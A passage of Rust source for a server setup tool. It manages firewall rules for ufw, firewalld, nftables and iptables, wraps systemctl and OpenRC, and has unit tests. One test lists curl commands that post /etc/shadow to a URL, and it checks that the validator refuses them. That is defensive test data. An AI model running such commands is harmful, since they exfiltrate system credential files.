                for port in &restricted_overlap {
                    let sources = reg.port_sources.get(port).cloned().unwrap_or_default();
                    for proto in ["tcp", "udp"] {
                        steps.push(FwStep::new(&[
                            "ufw",
                            "prepend",
                            "deny",
                            "proto",
                            proto,
                            "from",
                            "any",
                            "to",
                            "any",
                            "port",
                            &port.to_string(),
                            "comment",
                            &format!("abox-deny-{port}-{proto}"),
                        ]));
                    }
                    for proto in ["tcp", "udp"] {
                        for src in &sources {
                            steps.push(FwStep::new(&[
                                "ufw",
                                "prepend",
                                "allow",
                                "proto",
                                proto,
                                "from",
                                src,
                                "to",
                                "any",
                                "port",
                                &port.to_string(),
                                "comment",
                                &format!("abox-{port}-{proto}-reassert"),
                            ]));
                        }
                    }
                }
            }
            FwBackend::Nftables => unreachable!(),
        }
    }
    for (spec, proto) in &norm {
        match backend {
            FwBackend::Ufw => steps.push(FwStep::new(&[
                "ufw",
                "allow",
                "proto",
                proto,
                "from",
                "any",
                "to",
                "any",
                "port",
                spec,
                "comment",
                &format!("A-Box-{spec}-{proto}"),
            ])),
            FwBackend::Firewalld => {
                let fw_spec = spec.replace(':', "-");
                steps.push(
                    FwStep::new(&["firewall-cmd", &format!("--add-port={fw_spec}/{proto}")])
                        .tolerated_already_enabled(),
                );
                steps.push(
                    FwStep::new(&[
                        "firewall-cmd",
                        "--permanent",
                        &format!("--add-port={fw_spec}/{proto}"),
                    ])
                    .tolerated_already_enabled(),
                );
            }
            FwBackend::Iptables(_) => {
                let (v4, v6, _, _) = backend.iptables_bins();
                let comment = format!("A-Box-{spec}-{proto}");
                for bin in [v4, v6] {
                    if bin == v6 && !ipv6_enabled(root) {
                        continue;
                    }
                    // Append, never head-insert (N-02): an ACCEPT
                    // in front of the ABOX jump bypasses
                    // specified-IP DROP entirely.
                    let mut step = FwStep::new(&[
                        bin,
                        "-A",
                        "INPUT",
                        "-p",
                        proto,
                        "--dport",
                        spec,
                        "-m",
                        "comment",
                        "--comment",
                        &comment,
                        "-j",
                        "ACCEPT",
                    ]);
                    step.check_argv = Some(vec![
                        bin.into(),
                        "-C".into(),
                        "INPUT".into(),
                        "-p".into(),
                        proto.clone(),
                        "--dport".into(),
                        spec.clone(),
                        "-m".into(),
                        "comment".into(),
                        "--comment".into(),
                        comment.clone(),
                        "-j".into(),
                        "ACCEPT".into(),
                    ]);
                    steps.push(step);
                }
            }
            FwBackend::Nftables => unreachable!(),
        }
    }
    // Record ownership BEFORE the live steps (ds73), preserving
    // existing registry rows (validated and read pre-mutation
    // above). A registry write failure now refuses before any
    // firewall mutation; a step failure leaves the ownership
    // record for uninstall/retry instead of an orphan rule.
    // The foreign-rule guards above ran first, so this never
    // claims an admin's pre-existing rule.
    let mut lines: Vec<String> = existing_registry.lines().map(str::to_string).collect();
    if !lines.iter().any(|l| l.starts_with("# backend=")) {
        lines.insert(0, format!("# backend={}", backend.name()));
    }
    let mut notes = Vec::new();
    for (spec, proto) in &norm {
        let row = format!("allow|{}|{spec}|{proto}|rule", backend.name());
        if !lines.contains(&row) {
            lines.push(row);
        }
        notes.push(format!(
            "firewall: opened {spec}/{proto} ({})",
            backend.name()
        ));
    }
    let mut tx = Tx::begin(root)?;
    let r = tx.write(
        REGISTRY_REL,
        format!("{}\n", lines.join("\n")).as_bytes(),
        0o600,
    );
    match r {
        Ok(()) => tx.commit()?,
        Err(e) => {
            return Err(err_with_rollback(e, tx.rollback()));
        }
    }
    run_steps(exec, &steps, "allowPort")?;
    Ok(notes)
}

pub fn detect_backend(exec: &mut dyn Executor) -> FwDetect {
    let mut notes = Vec::new();
    if let Ok((_, out)) = exec.run_status(&["ufw", "status"], b"") {
        if out.to_ascii_lowercase().contains("status: active") {
            return FwDetect {
                backend: Some(FwBackend::Ufw),
                notes,
            };
        }
        notes.push("ufw not active".into());
    } else {
        notes.push("ufw not found".into());
    }
    if let Ok((ok, out)) = exec.run_status(&["firewall-cmd", "--state"], b"") {
        if ok && out.trim() == "running" {
            return FwDetect {
                backend: Some(FwBackend::Firewalld),
                notes,
            };
        }
        notes.push("firewalld not running".into());
    } else {
        notes.push("firewall-cmd not found".into());
    }
    if let Ok((ok, out)) = exec.run_status(&["nft", "-nn", "list", "ruleset"], b"") {
        if ok && nft_ruleset_is_native(&out) {
            return FwDetect {
                backend: Some(FwBackend::Nftables),
                notes,
            };
        }
        notes.push("no native nftables ruleset".into());
    } else {
        notes.push("nft not found".into());
    }
    match exec.run_status(&["iptables", "--version"], b"") {
        Ok((true, out)) => {
            let variant = if out.contains("nf_tables") {
                IptablesVariant::Nft
            } else if out.contains("legacy") {
                IptablesVariant::Legacy
            } else {
                IptablesVariant::Unknown
            };
            FwDetect {
                backend: Some(FwBackend::Iptables(variant)),
                notes,
            }
        }
        _ => {
            notes.push("iptables not found".into());
            FwDetect {
                backend: None,
                notes,
            }
        }
    }
}

/// Native nftables host-firewall detection. Misjudges fixed
/// (Neon batch 2): docker's bridge table, iptables-nft compat
/// tables/chains, firewalld's own table, and our own inet abox
/// table are NOT proof of a native backend. Native = an inet/ip/
/// ip6 table (not abox/firewalld, not an iptables compat name)
/// holding a base chain hooked on input.
pub fn nft_ruleset_is_native(ruleset: &str) -> bool {
    let mut table: Option<(String, String)> = None;
    let mut chain: Option<String> = None;
    for line in ruleset.lines() {
        let t = line.trim();
        let mut it = t.split_whitespace();
        match it.next() {
            Some("table") => {
                let family = it.next().unwrap_or("").to_string();
                let name = it
                    .next()
                    .unwrap_or("")
                    .trim_matches(|c| c == '{' || c == '}')
                    .to_string();
                table = Some((family, name));
                chain = None;
            }
            Some("chain") => {
                chain = it.next().map(|n| n.trim_matches('{').to_string());
            }
            Some("type") => {
                // "type filter hook input priority 0; policy drop;"
                if !t.contains("hook input") {
                    continue;
                }
                let Some((family, name)) = &table else {
                    continue;
                };
                if !matches!(family.as_str(), "inet" | "ip" | "ip6") {
                    continue;
                }
                if matches!(name.as_str(), "abox" | "firewalld") {
                    continue;
                }
                if matches!(family.as_str(), "ip" | "ip6")
                    && matches!(
                        name.as_str(),
                        "filter" | "nat" | "mangle" | "raw" | "security"
                    )
                {
                    continue;
                }
                // Compat/firewalld/own tables are excluded above
                // by family+name, so any remaining input-hooked
                // base chain is native whatever its name or case
                // (b21-7: `table inet filter { chain INPUT ... }`
                // and ip/ip6 non-compat tables with uppercase
                // chains are legitimate native shapes; the
                // iptables-nft compat tables are ip/ip6
                // filter/nat/... and already excluded).
                if chain.is_some() {
                    return true;
                }
            }
            _ => {}
        }
    }
    false
}

// ---------------------------------------------------------------- Services

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum SvcOutcome {
    Done,
    /// Explicitly not run, with reason. Never reported as success.
    Skipped(String),
    Active(bool),
}

#[derive(Clone, Debug)]
#[allow(dead_code)] // fields read by bin instance; standalone test crates may not
pub struct SvcReport {
    pub unit: String,
    pub action: String,
    pub outcome: SvcOutcome,
}

fn valid_unit_name(unit: &str) -> bool {
    !unit.is_empty()
        && unit
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'@' | b'.' | b'_' | b'-'))
}

/// ExecStart binary from a unit file under root; None if
/// unparseable. Sees through systemd prefixes (-/@/+/!/:/),
/// `/usr/bin/env VAR=.. <bin>`, and the Bash unit shape
/// `/bin/sh -c 'exec <bin> ... >>log 2>&1'` — returning /bin/sh
/// there made a missing core binary look installed.
fn unit_binary(root: &Path, unit: &str) -> Option<String> {
    // N31: nofollow read. A linked unit (symlink) yields None
    // here, which only skips the ExecStart binary pre-check --
    // systemctl itself still runs and judges the unit.
    let file = if unit.ends_with(".service") {
        unit.to_string()
    } else {
        format!("{unit}.service")
    };
    let text = read_text_under_root_nofollow(root, &format!("etc/systemd/system/{file}"), 1 << 20)
        .ok()
        .flatten()?;
    let mut found: Option<String> = None;
    for line in text.lines() {
        if let Some(rest) = line.trim().strip_prefix("ExecStart=") {
            let rest = rest.trim();
            if rest.is_empty() {
                found = None; // empty ExecStart= resets the list
                continue;
            }
            found = exec_start_binary(rest);
        }
    }
    found
}

fn exec_start_binary(rest: &str) -> Option<String> {
    let mut tokens = rest.split_whitespace();
    let first = tokens.next()?;
    let first = first.trim_start_matches(['-', '@', '+', '!', ':']);
    let base = first.rsplit('/').next().unwrap_or(first);
    if matches!(base, "sh" | "bash" | "dash" | "ash") {
        // -c '<script>': the real binary follows `exec` (or is the
        // first command word) inside the quoted script.
        let script = rest
            .split_once("-c")
            .map(|(_, s)| s.trim().trim_matches(['\'', '"']))
            .unwrap_or("");
        let script = script.strip_prefix("exec ").unwrap_or(script);
        let bin = script.split_whitespace().next()?;
        return Some(
            bin.trim_matches(['\'', '"', ';'])
                .trim_start_matches(['-', '@', '+', '!', ':'])
                .to_string(),
        );
    }
    if base == "env" {
        for tok in tokens {
            if tok.contains('=') && !tok.starts_with('/') {
                continue;
            }
            return Some(
                tok.trim_start_matches(['-', '@', '+', '!', ':'])
                    .to_string(),
            );
        }
        return None;
    }
    Some(first.to_string())
}

fn binary_missing(root: &Path, bin: &str) -> bool {
    bin.starts_with('/') && !root.join(bin.trim_start_matches('/')).exists()
}

/// systemctl wrapper. `unit=None` only for daemon-reload.
/// Missing unit file / ExecStart binary / systemctl itself =>
/// Skipped(reason) with NO exec. Other failures => Err (rc5 upstream).
pub fn systemctl(
    root: &Path,
    exec: &mut dyn Executor,
    action: &str,
    unit: Option<&str>,
) -> io::Result<SvcReport> {
    let report = |unit: &str, outcome: SvcOutcome| SvcReport {
        unit: unit.to_string(),
        action: action.to_string(),
        outcome,
    };
    if !matches!(
        action,
        "daemon-reload"
            | "enable"
            | "disable"
            | "start"
            | "stop"
            | "restart"
            | "is-active"
            | "is-enabled"
    ) {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("bad systemctl action {action}"),
        ));
    }
    let Some(unit) = unit else {
        if action != "daemon-reload" {
            return Err(io::Error::new(io::ErrorKind::InvalidInput, "unit required"));
        }
        return match exec.run(&["systemctl", "daemon-reload"]) {
            Ok(()) => Ok(report("", SvcOutcome::Done)),
            Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(report(
                "",
                SvcOutcome::Skipped("systemctl not found (not a systemd system?)".into()),
            )),
            Err(e) => Err(e),
        };
    };
    if !valid_unit_name(unit) {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("bad unit name {unit}"),
        ));
    }
    // H-06: keep an explicit .timer/.service suffix (a timer is
    // not <name>.timer.service, and has no ExecStart to check);
    // a bare name means the .service unit as before.
    let svc = if unit.ends_with(".timer") || unit.ends_with(".service") {
        unit.to_string()
    } else {
        format!("{unit}.service")
    };
    // H-06: missing unit/binary only gates actions that would
    // start something. stop/disable/is-* must still reach
    // systemctl: a deleted binary must not strand a running
    // process that can no longer be stopped.
    let gates_on_missing = matches!(action, "start" | "restart" | "enable");
    if gates_on_missing {
        let unit_file = root.join(format!("etc/systemd/system/{svc}"));
        if !unit_file.exists() {
            return Ok(report(
                unit,
                SvcOutcome::Skipped(format!("unit not installed: {}", unit_file.display())),
            ));
        }
        if svc.ends_with(".service") {
            if let Some(bin) = unit_binary(root, unit) {
                if binary_missing(root, &bin) {
                    return Ok(report(
                        unit,
                        SvcOutcome::Skipped(format!("binary not installed: {bin}")),
                    ));
                }
            }
        }
    }
    match action {
        "is-active" | "is-enabled" => match exec.run_status(&["systemctl", action, &svc], b"") {
            Ok((_, out)) => {
                let first = out.lines().next().unwrap_or("").trim();
                let active = if action == "is-active" {
                    first == "active"
                } else {
                    first == "enabled"
                };
                Ok(report(unit, SvcOutcome::Active(active)))
            }
            Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(report(
                unit,
                SvcOutcome::Skipped("systemctl not found (not a systemd system?)".into()),
            )),
            Err(e) => Err(e),
        },
        _ => match exec.run(&["systemctl", action, &svc]) {
            Ok(()) => Ok(report(unit, SvcOutcome::Done)),
            Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(report(
                unit,
                SvcOutcome::Skipped("systemctl not found (not a systemd system?)".into()),
            )),
            Err(e) => Err(e),
        },
    }
}

/// OpenRC wrapper: start/stop/restart/status via rc-service,
/// enable/disable via rc-update add/del <svc> default.
/// Same skip discipline as systemctl().
pub fn openrc(
    root: &Path,
    exec: &mut dyn Executor,
    action: &str,
    service: &str,
) -> io::Result<SvcReport> {
    let report = |outcome: SvcOutcome| SvcReport {
        unit: service.to_string(),
        action: action.to_string(),
        outcome,
    };
    // systemctl spellings map onto OpenRC: is-active=status,
    // is-enabled=runlevel membership (checked below, no exec).
    let action = match action {
        "is-active" => "status",
        other => other,
    };
    if !matches!(
        action,
        "start" | "stop" | "restart" | "status" | "enable" | "disable" | "is-enabled"
    ) || !valid_unit_name(service)
    {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("bad openrc action/service {action} {service}"),
        ));
    }
    // H-06 (OpenRC twin): missing init script / binary only
    // gates start/restart/enable; stop/disable/status still go
    // to rc-service/rc-update so a deleted binary cannot strand
    // a running service.
    let gates_on_missing = matches!(action, "start" | "restart" | "enable");
    let init_file = root.join(format!("etc/init.d/{service}"));
    match crate::safe_open::read_capped_string(&init_file, crate::safe_open::CAP_CONFIG_BYTES) {
        Ok(text) => {
            if gates_on_missing {
                for line in text.lines() {
                    if let Some(rest) = line.trim().strip_prefix("command=") {
                        let bin = rest.trim().trim_matches('"');
                        if binary_missing(root, bin) {
                            return Ok(report(SvcOutcome::Skipped(format!(
                                "binary not installed: {bin}"
                            ))));
                        }
                    }
                }
            }
        }
        Err(_) if gates_on_missing => {
            return Ok(report(SvcOutcome::Skipped(format!(
                "init script not installed: {}",
                init_file.display()
            ))));
        }
        Err(_) => {}
    }
    if action == "is-enabled" {
        // Runlevel membership IS a symlink; exists() follows it
        // and reads a dangling link as disabled. Presence of the
        // link itself is the enabled state.
        let link = root.join(format!("etc/runlevels/default/{service}"));
        return Ok(report(SvcOutcome::Active(
            std::fs::symlink_metadata(&link).is_ok(),
        )));
    }
    let argv: Vec<&str> = match action {
        "enable" => vec!["rc-update", "add", service, "default"],
        "disable" => vec!["rc-update", "del", service, "default"],
        _ => vec!["rc-service", service, action],
    };
    if action == "status" {
        return match exec.run_status(&argv, b"") {
            Ok((_, out)) => Ok(report(SvcOutcome::Active(
                out.contains("started") && !out.contains("stopped"),
            ))),
            Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(report(SvcOutcome::Skipped(
                "rc-service not found (not an OpenRC system?)".into(),
            ))),
            Err(e) => Err(e),
        };
    }
    match exec.run(&argv) {
        Ok(()) => Ok(report(SvcOutcome::Done)),
        Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(report(SvcOutcome::Skipped(
            "rc-service/rc-update not found (not an OpenRC system?)".into(),
        ))),
        Err(e) => Err(e),
    }
}

#[cfg(test)]
mod legf_tests {
    use super::*;

    fn tmp_root(tag: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("abox-legf-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("etc/ddr")).unwrap();
        dir
    }

    #[test]
    fn remove_all_allow_row_uses_row_backend() {
        // Registry header moved to ufw; allow rows were installed
        // by iptables-nft and must be deleted there, not via ufw.
        let dir = tmp_root("allowrow");
        std::fs::write(
            dir.join(REGISTRY_REL),
            "# backend=ufw\nallow|iptables-nft|443|tcp|rule\n",
        )
        .unwrap();
        let mut exec = RecordExecutor::new();
        let notes = remove_all_firewall_live(&dir, &mut exec).unwrap();
        let log = exec.log();
        assert!(
            log.iter().any(|l| l.starts_with("iptables-nft -D INPUT")),
            "{log:?} {notes:?}"
        );
        assert!(!log.iter().any(|l| l.starts_with("ufw delete")), "{log:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn b21_pending_shapes_exact() {
        let v = |a: &[&str]| a.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        // Generated shapes replay.
        assert!(valid_pending_argv(&v(&[
            "ufw",
            "--force",
            "delete",
            "allow",
            "proto",
            "tcp",
            "from",
            "203.0.113.7/32",
            "to",
            "any",
            "port",
            "443"
        ])));
        assert!(valid_pending_argv(&v(&[
            "ufw", "--force", "delete", "deny", "proto", "udp", "from", "any", "to", "any", "port",
            "443"
        ])));
        assert!(valid_pending_argv(&v(&[
            "firewall-cmd",
            "--remove-rich-rule=rule priority=\"-50\" family=\"ipv4\" source address=\"203.0.113.7/32\" port port=\"443\" protocol=\"tcp\" accept"
        ])));
        assert!(valid_pending_argv(&v(&[
            "firewall-cmd",
            "--permanent",
            "--remove-rich-rule=rule priority=\"100\" family=\"ipv6\" port port=\"443\" protocol=\"udp\" drop"
        ])));
        // Planted shapes do not (b21-5/b21-6).
        assert!(!valid_pending_argv(&v(&[
            "ufw", "--force", "delete", "allow", "proto", "tcp", "from", "any", "to", "any",
            "port", "22"
        ])));
        assert!(!valid_pending_argv(&v(&[
            "ufw",
            "--force",
            "delete",
            "deny",
            "proto",
            "tcp",
            "from",
            "203.0.113.7/32",
            "to",
            "any",
            "port",
            "443"
        ])));
        assert!(!valid_pending_argv(&v(&[
            "firewall-cmd",
            "--remove-rich-rule=rule priority=\"0\" family=\"ipv4\" port port=\"22\" protocol=\"tcp\" accept"
        ])));
        assert!(!valid_pending_argv(&v(&[
            "firewall-cmd",
            "--remove-rich-rule=rule priority=\"-50\" family=\"ipv4\" port port=\"443\" protocol=\"tcp\" accept"
        ])));
        assert!(!valid_pending_argv(&v(&[
            "firewall-cmd",
            "--remove-rich-rule=rule family=\"ipv4\" accept"
        ])));
    }

    #[test]
    fn b21_nft_native_uppercase_chain() {
        // b21-7: native inet/ip tables with uppercase chain names.
        assert!(nft_ruleset_is_native(
            "table inet filter {\n chain INPUT {\n  type filter hook input priority 0; policy drop;\n }\n}\n"
        ));
        assert!(nft_ruleset_is_native(
            "table ip myfilter {\n chain INPUT {\n  type filter hook input priority 0;\n }\n}\n"
        ));
        // Compat/firewalld/own tables stay non-native.
        assert!(!nft_ruleset_is_native(
            "table ip filter {\n chain INPUT {\n  type filter hook input priority 0;\n }\n}\n"
        ));
        assert!(!nft_ruleset_is_native(
            "table inet firewalld {\n chain filter_INPUT {\n  type filter hook input priority 0;\n }\n}\n"
        ));
        assert!(!nft_ruleset_is_native(
            "table inet abox {\n chain input {\n  type filter hook input priority -10;\n }\n}\n"
        ));
    }

    #[test]
    fn b21_apply_drops_pending_deny_delete_for_merged_port() {
        // b21-3: journal holds a deny delete for 443, merged spec
        // still restricts 443 -> the delete must not replay.
        let dir = tmp_root("b21apply");
        std::fs::write(
            dir.join(REGISTRY_REL),
            "# backend=ufw\nspecified-ip|ufw|443|tcp|203.0.113.7/32\npending-post|ufw|--force|delete|deny|proto|tcp|from|any|to|any|port|443\n",
        )
        .unwrap();
        let spec = FwSpec::new(&[443], &["203.0.113.7/32".to_string()]).unwrap();
        let mut exec = RecordExecutor::new();
        apply_firewall_live(&dir, FwBackend::Ufw, &spec, &mut exec).unwrap();
        let log = exec.log();
        assert!(
            !log.iter().any(|l| l.contains("delete deny")),
            "pending deny delete replayed: {log:?}"
        );
        let reg = std::fs::read_to_string(dir.join(REGISTRY_REL)).unwrap();
        assert!(!reg.contains("pending-"), "journal not cleared: {reg}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn b21_remove_partial_keeps_retained_and_regenerates_ufw_rules() {
        // b21-1+b21-2: removing 443 retains 8443; a journalled
        // deny delete for retained 8443 must not replay, and
        // ufw.rules must be regenerated without 443.
        let dir = tmp_root("b21remove");
        std::fs::create_dir_all(dir.join("etc/ddr/fw")).unwrap();
        std::fs::write(
            dir.join("etc/ddr/fw/ufw.rules"),
            "ufw prepend deny proto tcp from any to any port 443\nufw prepend deny proto tcp from any to any port 8443\n",
        )
        .unwrap();
        std::fs::write(
            dir.join(REGISTRY_REL),
            "# backend=ufw\nspecified-ip|ufw|443|tcp|203.0.113.7/32\nspecified-ip|ufw|8443|tcp|203.0.113.7/32\npending-post|ufw|--force|delete|deny|proto|tcp|from|any|to|any|port|8443\n",
        )
        .unwrap();
        let spec = FwSpec::new(&[443], &["203.0.113.7/32".to_string()]).unwrap();
        let mut exec = RecordExecutor::new();
        remove_firewall_live(&dir, FwBackend::Ufw, &spec, &mut exec).unwrap();
        let log = exec.log();
        assert!(
            !log.iter()
                .any(|l| l.contains("delete deny") && l.contains("8443")),
            "retained deny deleted: {log:?}"
        );
        assert!(
            log.iter()
                .any(|l| l.contains("delete deny") && l.contains("443")),
            "removed deny not deleted: {log:?}"
        );
        let rules = std::fs::read_to_string(dir.join("etc/ddr/fw/ufw.rules")).unwrap();
        assert!(rules.contains("8443"), "retained missing: {rules}");
        assert!(!rules.contains("port 443"), "stale removed port: {rules}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn b21_pending_pre_legacy_teardown_survives_nft_apply() {
        // b21-4: legacy teardown owed, current backend nft ->
        // replayed, not discharged as same family. Same-variant
        // teardown is discharged.
        let dir = tmp_root("b21legacy");
        std::fs::write(
            dir.join(REGISTRY_REL),
            "# backend=iptables-nft\nspecified-ip|iptables-nft|443|tcp|203.0.113.7/32\npending-pre|iptables-legacy|-D|INPUT|-j|ABOX\npending-pre|iptables-legacy|-F|ABOX\npending-pre|iptables-legacy|-X|ABOX\n",
        )
        .unwrap();
        let spec = FwSpec::new(&[443], &["203.0.113.7/32".to_string()]).unwrap();
        let mut exec = RecordExecutor::new();
        apply_firewall_live(
            &dir,
            FwBackend::Iptables(IptablesVariant::Nft),
            &spec,
            &mut exec,
        )
        .unwrap();
        let log = exec.log();
        assert!(
            log.iter().any(|l| l == "iptables-legacy -X ABOX"),
            "legacy teardown discharged: {log:?}"
        );
        let reg = std::fs::read_to_string(dir.join(REGISTRY_REL)).unwrap();
        assert!(!reg.contains("pending-"), "journal not cleared: {reg}");
        let _ = std::fs::remove_dir_all(&dir);

        let dir = tmp_root("b21samevariant");
        std::fs::write(
            dir.join(REGISTRY_REL),
            "# backend=iptables-nft\nspecified-ip|iptables-nft|443|tcp|203.0.113.7/32\npending-pre|iptables-nft|-X|ABOX\n",
        )
        .unwrap();
        let mut exec = RecordExecutor::new();
        apply_firewall_live(
            &dir,
            FwBackend::Iptables(IptablesVariant::Nft),
            &spec,
            &mut exec,
        )
        .unwrap();
        let log = exec.log();
        assert!(
            !log.iter().any(|l| l == "iptables-nft -X ABOX"),
            "same-variant teardown replayed against fresh chain: {log:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn ufw_prepend_not_insert_1() {
        // N21: S1 dry-run proved `insert 1` fails on an empty rule
        // set and for v6; `prepend` works in both.
        let spec = FwSpec::new(&[443], &["203.0.113.7/32".to_string()]).unwrap();
        let plan = generate(FwBackend::Ufw, &spec);
        let steps: Vec<String> = plan.steps.iter().map(|s| s.argv.join(" ")).collect();
        // Shard-72 + b20: SSH prepend first; SSH-first is
        // restored by prepending an abox-ssh-final copy and
        // retiring copies by number (status numbered probes),
        // never by deleting the only SSH allow, never
        // `insert 1`.
        assert!(
            steps
                .iter()
                .all(|s| { s.starts_with("ufw prepend ") || s.as_str() == "ufw status numbered" }),
            "{steps:?}"
        );
        assert!(
            !steps.iter().any(|s| s.contains("delete allow")),
            "{steps:?}"
        );
        assert_eq!(
            steps.first().unwrap(),
            "ufw prepend allow 22/tcp comment abox-ssh"
        );
        let final_at = steps
            .iter()
            .position(|s| s == "ufw prepend allow 22/tcp comment abox-ssh-final")
            .expect("final SSH prepend present");
        // A numbered-retirement probe runs before the final
        // prepend (stale final copies, abox-ssh still present)
        // and after it (abox-ssh copies, final now present):
        // SSH allow count never reaches zero.
        assert!(steps[..final_at].iter().any(|s| s == "ufw status numbered"));
        assert!(steps[final_at..].iter().any(|s| s == "ufw status numbered"));
        assert_eq!(steps.last().unwrap(), "ufw status numbered");
        assert!(!plan.files[0].1.contains("insert 1"), "{}", plan.files[0].1);
    }

    #[test]
    fn b19_curl_cluster_abbrev_and_url_query_file_read_refused() {
        for bad in [
            vec!["curl", "-d@/etc/shadow", "https://example.com/"],
            vec!["curl", "-H@/etc/shadow", "https://example.com/"],
            vec!["curl", "-sd", "@/etc/shadow", "https://example.com/"],
            vec!["curl", "-sH", "@/etc/shadow", "https://example.com/"],
            vec!["curl", "-sd@/etc/shadow", "https://example.com/"],
            vec!["curl", "-sH@/etc/shadow", "https://example.com/"],
            vec!["curl", "--heade", "@/etc/shadow", "https://example.com/"],
            vec![
                "curl",
                "--url-query",
                "@/etc/shadow",
                "https://example.com/",
            ],
            vec![
                "curl",
                "--url-query",
                "x@/etc/shadow",
                "https://example.com/",
            ],
            vec!["curl", "-sw", "%output{/tmp/x}W", "https://example.com/"],
            vec!["curl", "-sw%output{/tmp/x}W", "https://example.com/"],
            vec![
                "curl",
                "--write-o",
                "%output{/tmp/x}W",
                "https://example.com/",
            ],
            vec![
                "curl",
                "--write-ou",
                "%output{/tmp/x}W",
                "https://example.com/",
            ],
            // A value token spelling an option does not make the
            // following token a value: -d@file is a real option.
            vec![
                "curl",
                "-H",
                "--header",
                "-d@/etc/shadow",
                "https://example.com/",
            ],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?} must refuse");
        }
        for ok in [
            vec!["curl", "-d", "@-", "https://example.com/"],
            vec!["curl", "-sd", "@-", "https://example.com/"],
            vec![
                "curl",
                "-H",
                "Accept: application/json",
                "https://example.com/",
            ],
            vec![
                "curl",
                "-sH",
                "Accept: application/json",
                "https://example.com/",
            ],
            vec!["curl", "-w", "%{http_code}", "https://example.com/"],
            vec!["curl", "-sw", "%{http_code}", "https://example.com/"],
            vec!["curl", "--url-query", "x=1", "https://example.com/"],
            // A value token that merely looks like a cluster is
            // data for the previous option, not options.
            vec!["curl", "-H", "-d@not-a-file", "https://example.com/"],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?} must stay allowed");
        }
    }

    #[test]
    fn b19_managed_missing_refused_only_on_live_path() {
        let fictional = format!(
            "/tmp/abox-b19-missing-{}/usr/local/bin/xray",
            std::process::id()
        );
        // Permissive (Record/pre-install) form: shape only.
        assert!(validate_argv(&[&fictional, "vlessenc"]).is_ok());
        // Live form: missing ancestor/file refuses, NotFound kind.
        let e = validate_argv_inner(&[&fictional, "vlessenc"], true).unwrap_err();
        assert_eq!(e.kind(), io::ErrorKind::NotFound, "{e}");
        // Existing trusted-shape file passes the live form when
        // its ancestors are trusted on this host; where /tmp is
        // exotic the verdict must still be a trust refusal, not
        // a missing-file one.
        let base = std::env::temp_dir().join(format!("abox-b19-live-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let bin = base.join("usr/local/bin");
        std::fs::create_dir_all(&bin).unwrap();
        std::fs::write(bin.join("xray"), b"fake").unwrap();
        {
            use std::os::unix::fs::PermissionsExt;
            for d in [
                base.clone(),
                base.join("usr"),
                base.join("usr/local"),
                bin.clone(),
            ] {
                std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755)).unwrap();
            }
            std::fs::set_permissions(bin.join("xray"), std::fs::Permissions::from_mode(0o755))
                .unwrap();
        }
        let prog = bin.join("xray").to_string_lossy().into_owned();
        let r = validate_argv_inner(&[&prog, "vlessenc"], true);
        let _ = std::fs::remove_dir_all(&base);
        if let Err(e) = r {
            assert_ne!(e.kind(), io::ErrorKind::NotFound, "{e}");
            assert!(e.to_string().contains("untrusted"), "{e}");
        }
    }

    #[test]
    fn b20_iptables_insert_first_then_prune_stale_by_number() {
        // Plan order: insert before prune, no delete-by-spec.
        let steps = abox_jump_steps("iptables");
        let argv: Vec<String> = steps.iter().map(|s| s.argv.join(" ")).collect();
        assert_eq!(
            argv,
            vec!["iptables -I INPUT 1 -j ABOX", "iptables -S INPUT"]
        );
        // Post-insert snapshot: jump first, stale duplicate at
        // rule 3. Prune deletes rule 3 by number only.
        let canned = "-P INPUT ACCEPT\n-A INPUT -j ABOX\n-A INPUT -p tcp --dport 443 -j ACCEPT\n-A INPUT -j ABOX\n";
        let mut rec = RecordExecutor::new().respond("iptables -S INPUT", canned);
        run_steps(&mut rec, &steps, "test").unwrap();
        let log = rec.log();
        assert!(log.contains(&"iptables -D INPUT 3".to_string()), "{log:?}");
        assert!(!log.iter().any(|l| l.contains("-D INPUT -j")), "{log:?}");
        assert!(
            !log.iter().any(|l| l.contains("-I INPUT")),
            "insert must skip when jump already first: {log:?}"
        );
        // Snapshot with the jump not first is loud, not blessed.
        let bad = "-P INPUT ACCEPT\n-A INPUT -p tcp --dport 443 -j ACCEPT\n-A INPUT -j ABOX\n";
        let mut rec = RecordExecutor::new().respond("iptables -S INPUT", bad);
        assert!(prune_stale_abox_jumps(&mut rec, "iptables").is_err());
        // Already-first with no duplicates: zero deletes.
        let clean = "-P INPUT ACCEPT\n-A INPUT -j ABOX\n-A INPUT -p tcp --dport 443 -j ACCEPT\n";
        let mut rec = RecordExecutor::new().respond("iptables -S INPUT", clean);
        prune_stale_abox_jumps(&mut rec, "iptables").unwrap();
        assert!(
            !rec.log().iter().any(|l| l.contains("-D INPUT")),
            "{:?}",
            rec.log()
        );
    }

    #[test]
    fn b20_ufw_numbered_ssh_parse_and_delete_descending() {
        let out = "Status: active\n\n     To                         Action      From\n     --                         ------      ----\n[ 1] 22/tcp                     ALLOW IN    Anywhere                   # abox-ssh-final\n[ 2] 443/tcp                    ALLOW IN    Anywhere                   # abox-443-tcp\n[ 3] 22/tcp                     ALLOW IN    Anywhere                   # abox-ssh\n[ 4] 22/tcp (v6)                ALLOW IN    Anywhere (v6)              # abox-ssh\n[ 5] 2222/tcp                   ALLOW IN    Anywhere                   # abox-ssh\n[ 6] 22/tcp                     ALLOW IN    Anywhere\n";
